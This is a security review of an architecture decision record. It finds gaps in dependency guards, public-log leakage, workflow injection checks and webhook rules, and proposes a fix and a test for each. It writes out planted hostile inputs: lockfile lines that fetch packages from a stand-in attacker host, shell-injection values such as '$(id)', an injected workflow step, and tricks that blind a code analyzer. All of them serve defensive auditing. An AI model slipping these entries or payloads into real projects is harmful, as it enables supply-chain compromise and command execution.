# Security review: ADR-0004, checkable architecture (branch checkout `/tmp/rev-security`, commit `c521d02`), round 1

## Verdict: go, with conditions
The shape is right: declared files, guards that only read, no token that can change a platform, one pinned analyzer with the project's own rules, and "couldn't read" never counted as "matches". Two gaps block it as written. The threat model credits two guards with checking the analyzer's lockfile, and neither reads it (SEC-01). The public-repository mitigation moves the weakness from the issue into places that are just as public (SEC-02). Both need a design change to a rule and a test, not a new approach. Eight more findings should be fixed in the same revision; most can become security acceptance criteria.

What I ran: the three stacks scaffolded from this commit, their guards run against planted bad files, and Semgrep 1.190.0 installed in a scratch folder and scanned with a local rule. External pages were read through a fetch tool that returns quotes and may serve a stored copy; the copy's date is given where it matters.

## A. Blocking issues

### SEC-01: Nothing checks the analyzer's lockfile, on any stack (§2 rule 9; §4, "The required check job")
§4 says a compromised package is stopped by "Hashed lockfile, 14-day age (`guard:dependencies`, `guard:dependency-age`)". Neither guard reads a Python lockfile under `tools/`:
- Node stacks: `adapters/common/templates/scripts/dependencies.mjs:97-101` collects only `tools/*/package.json` and `package-lock.json`.
- python-service: `adapters/stack/python-service/templates/scripts/dependencies.py:188-193` reads the root `requirements.txt`; `tools_here()` (173-180) finds only npm tools.

**Reproduced.** With `dependencyGuard` on, I put this in `tools/sast/requirements.txt` of a scaffold of each stack: `--extra-index-url https://evil.example/simple`, an unpinned `semgrep`, and `left @ https://evil.example/left-1.0.tar.gz`. `guard:dependencies` passed on all three (as did the control-file and SBOM tests on agent-bot and python-service), and `--age` exited 0 without mentioning the file.

What this leaves open:
- **Size.** Semgrep 1.190.0 installs 66 other packages (68 with pip and itself), including `mcp`, `starlette`, `uvicorn`, `cryptography` and 13 OpenTelemetry packages. "One new development dependency" understates the entry.
- **Code at install.** `guard:workflows` asks a pip install only for `--require-hashes` (`agent-bot/templates/tests/workflows.test.mjs:258`; the same on the other stacks). A hashed source distribution still runs its build code. Supply-chain rule 2 says scripts are off.
- **After install.** The SBOM reads only npm tool locks (`common/templates/scripts/sbom.mjs:7-8`), so the clocked advisory scan never sees these packages. Dependabot covers only `/` on every stack. A Critical in one of them has no path to the one-day deadline.
- **The age rule bites now.** 1.190.0 was uploaded 2026-12-17, so today it is 13 days old and too young under supply-chain rule 9.

`--require-hashes` in the workflow would refuse unhashed lines at install. It wouldn't refuse another index, a URL with a hash, or a package published yesterday.

**Condition:** on all three stacks, `guard:dependencies` and `guard:dependency-age` read every `tools/*/requirements.txt` with the checks python-service already applies to its root lockfile (exact pin, sha256 on every entry, one index, no URL), and the SBOM lists its packages. The install uses `--require-hashes --only-binary :all:`, and `guard:workflows` fails a pip install without both. The ADR says who raises the pin when an advisory lands, and how a project gets it within the deadline. §4 states the real package count.
**Test:** per stack, a fixture `tools/sast/requirements.txt` with each of: a second index, a URL, a missing hash, a range, and an entry too young (stubbed registry answer) fails and is named; a good one passes and appears in `sbom.cdx.json`; a workflow with `pip install --require-hashes` but no `--only-binary :all:` fails.

### SEC-02: In a public repository, the detail the issue hides is published elsewhere (§2 rules 11 and 13; §4, "Weaknesses, in a public repository"; §5)
The mitigation is that the public issue says only "settings differ; see the run by hand". On a public repository:
- **The run is public too.** GitHub asks only for a signed-in account and read access to see a run and its log ([run logs](https://docs.github.com/en/enterprise-server@3.23/actions/monitoring-and-troubleshooting-workflows/using-workflow-run-logs)). If the job prints the detail to the log or summary, as Health prints its reports (`health.yml`, `cat "$RUNNER_TEMP/site.txt"`), the issue links straight to it. The ADR doesn't say what the log holds.
- **The declared file is public.** `config/platform.json` commits the bypass list, the hosting, database and DNS settings, who checked each and when, and the project's monthly costs. GitHub withholds `bypass_actors` from readers without write access to the ruleset, to avoid leaking sensitive information ([REST: rules](https://docs.github.com/en/rest/repos/rules)). Rule 11 publishes that same list, plus the date anyone last looked.
- **The rulesets themselves are already public.** Those endpoints work without authentication for public repositories (same page), so hiding ruleset detail in the issue protects little. The sensitive part is what `byHand` adds.
- §5 says nothing new is collected and no person is named. That holds for the measures; `byHand` records who checked.

**Condition:** the ADR states what each output may hold on a public repository: issue, run log, run summary and the committed file. On a public repository the log and summary carry no more than the issue, and the owner gets detail by running the script locally. `byHand` there holds a name for the setting, a role instead of a person, a date and "as expected: yes or no", with expected values, bypass names and costs kept out of the repository (or the owner accepts publishing them, in §13). If the visibility can't be read, treat it as public. §5 is corrected.
**Test:** a fixture with a differing ruleset, a bypass name and a cost, run as public and as visibility unknown: none of those strings appears in stdout, stderr, the summary or the issue body. Run as private: the detail appears. `guard:platform-drift` fails a public project's file that holds a bypass name, an expected `byHand` value or a cost.

## B. Should fix

### SEC-03: Files that decide what the new guards check aren't all control files (§2 rules 9, 11, 12, 13; §4 row 1)
The ADR makes `config/architecture.json` and `config/platform.json` control files and stops there. `tools/` is a control path only in cloudflare-supabase (`playbook-guards.mjs:23`); agent-bot's list (`:19-22`) and python-service's (`playbook_guards.py:21-26`) don't have it. I changed `tools/sast/rules.yml` in a scaffold of each: the pull request summary said "No control file changed." An agent can loosen an analyzer rule and nothing points the owner to it. The default CODEOWNERS catch-all still asks for a review, which is why this isn't blocking, but `guard:control-files` deliberately doesn't count a catch-all.
The same applies to the scripts for layers, contracts, platform and measures, any analyzer ignore file, and `.node-version` / `.python-version`. Rule 12 moves the runtime choice for jobs holding the bot key (`ci.yml:110-114`, `release.yml:169-171`) out of a control file into one that isn't.
**Fix:** list all of them in every stack's `controlFiles` and CODEOWNERS, and have the version file accept one exact version only. **Test:** per stack, a change to each file is named in the summary; a version file holding `latest`, `nightly`, `lts/*` or a range fails.

### SEC-04: The analyzer can be blinded in ways rule 9 as written lets through (§2 rule 9)
Rule 9 fails a scan that "skipped one it should read". Measured with Semgrep 1.190.0, one rule against `eval(...)`:

| Trick | Result |
|---|---|
| Code after a syntax error the parser can't read | File listed as **scanned**, finding missed, a `PartialParsing` warning, exit 0 with `--error` when it's the only file |
| `tests/`, `vendor/`, `*.min.js` | Skipped by built-in defaults. `skipped` is null in the JSON unless `--verbose` is on |
| A file over the size limit (1.1 MB tried) | Skipped, same silence |
| A `.semgrepignore` in the repository | Named file skipped, not reported without `--verbose` |
| `// nosemgrep` with no reason | Finding gone, no trace in the output |

A suppression with any reason also passes, and nothing shows the owner a new one.
**Fix:** the guard builds its own list of source files from git and compares it with the analyzer's scanned list; any parse error or partial parse fails; ignore files, built-in ignores and the size limit are turned off or fail when they bite; `--disable-nosem` is on and the guard handles suppressions itself, naming each new one in the pull request summary. **Test:** each row above is a hostile fixture that must fail (baseline rule 26).
**Also:** "metrics off" isn't enough for D2's "sends nothing out". With `--metrics=off` alone and local rules, a scan opened 4 connections to `semgrep.dev`; adding `--disable-version-check` brought it to 0 in each repeat. One earlier run with both flags logged a single blocked attempt that I couldn't reproduce or attribute. Name both switches in the rule and test with a proxy that fails the scan on any connection.

### SEC-05: The new Release input meets a guard that doesn't catch injection, and the tag notes can be forged (§2 rule 13; §4 has no row for either)
- **Input.** The input lands in the job holding the bot's `contents: write` key (`release.yml:158-163`). `ci-standard.md` rule 8 forbids user input in a shell line, but no guard enforces it here: I added `echo "Incident: ${{ inputs.incident }}"` to the tag step and all 47 workflow tests passed. Only the owner can run Release, so the exposure is a pasted value, not a stranger's.
- **Notes.** The Release notes are built from `CHANGELOG.md` (`release.yml:210-212`), which the agent writes. A changelog line reading `Incident: #12` looks the same as the owner's. It would falsify the failure, recovery and rework measures.
**Fix:** pass the input by environment variable and accept only `^[1-9][0-9]{0,9}$`; have `guard:workflows` fail `${{ inputs.* }}` and `${{ github.event.* }}` inside any `run:`. Write the incident in the annotated tag's own message and read it only there, from tags trusted as ADR-0001's AC-26 defines, with a stated rule for stacks with no production branch. **Test:** hostile inputs (`1; id`, `$(id)`, a newline, `#1`) are refused; a changelog line `Incident: #12` changes no measure; the injected step above fails the guard.

### SEC-06: What the read-only token can't read is wider than the ADR says (§2 rule 11; §4 rows 3 and 4)
Reading rulesets needs only metadata access, so rule 11 works where rulesets exist. The gaps:
- **Other code-host settings are left out.** `byHand` covers the bypass list and "every setting on another platform". The repository's Actions permission settings need Administration read ([REST: Actions permissions](https://docs.github.com/en/rest/actions/permissions)), and the workflow token has no `administration` key ([token permissions](https://docs.github.com/en/enterprise-server@3.13/actions/how-tos/writing-workflows/choosing-what-your-workflow-does/controlling-permissions-for-github_token)). Default workflow permissions, "allow Actions to approve pull requests", environment branch limits and the collaborator list carry baseline rules 15 and 27, and appear nowhere.
- **Private repositories on the free plan have no rulesets** ([about rulesets](https://docs.github.com/en/repositories/configuring-branches-and-merges-in-your-repository/managing-rulesets/about-rulesets)). There the honest report is "protection isn't available on this plan", recorded once as an accepted risk. A weekly "couldn't read" that never clears teaches people to ignore the issue.
- **A hidden field isn't an empty one.** The job should report a missing `bypass_actors` as "not visible".
**Fix:** `byHand` lists those code-host settings by name in the seed; the plan case has its own state. **Test:** fixtures for a missing bypass field, a refused call, an empty ruleset list and a seed missing one of the named settings.

### SEC-07: The weekly check can stop, or be made to say "matches" (§2 rule 11)
- GitHub disables scheduled workflows in a public repository after 60 days without activity ([docs](https://docs.github.com/en/actions/how-tos/manage-workflow-runs/disable-and-enable-workflows)). A quiet project is where drift goes unseen, and "nobody notices" is the threat this row answers.
- The workflow also runs by hand. Rule 11 doesn't limit it to `main`. Health limits its job through an environment (`health.yml`, `environment: health`); this job has no secret, so nothing in the design stops a run from a branch whose `config/platform.json` has been weakened, which would close the open issue. An identity with write access can close the issue directly as well, so treat the issue as a notice, not a gate.
**Fix:** refuse any ref but `main`, in the job's condition and under `guard:workflows`; record the last successful comparison and have status-report and Release's summary say when it's older than 14 days. **Test:** the guard fails a `platform.yml` without the ref condition; a stale or absent last run is reported as "not checked", never as a match.

### SEC-08: The webhook rule is weaker than the sources it cites (§2 rule 8)
Signing ID, timestamp and raw body, constant-time comparison and one secret per endpoint match the [Standard Webhooks specification](https://github.com/standard-webhooks/standard-webhooks/blob/main/spec/standard-webhooks.md) and the [OWASP cheat sheet](https://cheatsheetseries.owasp.org/cheatsheets/Webhook_Security_Cheat_Sheet.html). Missing or loose:
- **Timestamp:** "more than five minutes old" accepts one from the future. OWASP refuses a difference in either direction.
- **Sender side:** nothing on requests to a customer-supplied address. Both sources warn about it, and it's baseline rule 9: https only, refuse internal addresses, check the address actually connected to, no unchecked redirects.
- **Receiver:** no body-size limit before the raw body is read, no fixed algorithm (downgrade), nothing on HTTPS.
- **Handled IDs:** no retention. OWASP keeps the processing record for the sender's whole retry period, and a replay ID for at least twice the tolerance. Retries need a fresh timestamp and signature, or a late retry is refused.
- **Secrets:** no size (the specification says 24 to 64 random bytes), and no rule to revoke at once, with no overlap, after a leak.
**Fix:** add these to the standard. **Test:** `review` is fair while no stack ships code; the ADR should name the hostile cases a first receiver must refuse (future timestamp, replayed ID, altered body, oversized body, old secret after revocation).

### SEC-09: Contract examples run the app's write operations wherever the check runs (§2 rule 7)
python-service "sends each request example to the app in process". Today's template keeps items in memory (`app.py`), so it's harmless. In a real project the `POST` handler writes to a database or calls a supplier, and the check also runs on a developer's machine with real settings present. `core/validation.md` already says tests can't reach live systems by accident.
**Fix:** the guard builds the app only through a project-named test factory with stand-ins, and refuses to run when none is declared or when outbound connections aren't blocked. Examples hold no real personal data. **Test:** an example whose handler opens a socket fails the guard.

### SEC-10: Deferring the running-site scan is sound, but leaves a cheap gap and a loose trigger (D3; §2 rule 10)
I agree with (a): the container would hold staging's access secret for little return. Two problems with the reasoning:
- "It mostly checks response headers" is a reason to check them ourselves. Baseline rule 12b is `review` only, and neither `smoke.mjs` nor `health.mjs` looks at one (I searched both).
- "Reconsider when a project has its own server **and** sign-in" is too late. python-service is its own server today.
**Fix:** the smoke test asserts rule 12b's headers on staging and production, with no new tool. Reopen D3 when a project has its own public server **or** sign-in, or handles payments. **Test:** a fixture response missing each header fails.

## C. Nice to have
- **SEC-11: The analyzer's place in the job.** The Check job's checkout doesn't set `persist-credentials: false` (`ci.yml:57-60`), so third-party code there can read the job's token, and `guard:workflows` didn't object. It's read-only, but on a private repository it reads the code and pull requests. Set it to false, and install and run the analyzer last, so a bad package can't touch the steps after it.
- **SEC-12: `SECURITY.md`.** Fail the check while its contact is still a placeholder, and add "private reporting is on" to `byHand`.
- **SEC-13: Say that `guard:layers` isn't a security boundary.** The forbidden names for `src/core.js` leave out `globalThis`, `self`, `XMLHttpRequest`, `navigator`, `eval` and `Function`. The text reader should also have hostile fixtures (a quote inside a regular expression, a template literal) that fail rather than hide an import.

## D. What's good and should stay
- No workflow gets a token that can change a platform, and D1 (a) for that reason.
- "Couldn't read" is never "matches", and the bypass-list limit is stated openly. The claim is right: GitHub returns that list only to someone with write access to the ruleset.
- The project's own rules, never fetched ones: a pinned tool with changing rules isn't pinned.
- Failing on an unknown schema word, an unreadable import or an empty scan.
- Issue text printed as code, cut to length and passed from a file.
- Measures never gate anything, which keeps SEC-05's forgery from mattering more.

## E. Claims in the design that are wrong against the code
| Claim (§) | What the code does | Evidence |
|---|---|---|
| The analyzer's lockfile and package age are checked by `guard:dependencies` and `guard:dependency-age` (§4) | Neither reads a Python lockfile under `tools/`, on any stack | `dependencies.mjs:97-101`; `dependencies.py:173-193`; reproduced, both pass |
| In a public repository the detail stays out of public view (§4) | The run, its log and `config/platform.json` are public as well | GitHub's run-log page; `health.yml` prints its reports to the log |
| Metrics off means nothing is sent (§2 rule 9, D2) | A version check still contacts the vendor unless it's turned off too | 4 connections with `--metrics=off`, 0 with `--disable-version-check` added |
| The guards' rules are covered as control files (§4 row 1) | `tools/` is a control path on one stack of three | `playbook-guards.mjs`, `playbook_guards.py`; "No control file changed" on the other two |

## Risk register
SEC-01 and SEC-02 are design gaps, closed by the ADR's next draft. Two exist on `main` today and belong in the register whatever happens to this ADR: `guard:workflows` doesn't catch an input in a shell line (SEC-05), and the Check job keeps its token on disk (SEC-11).
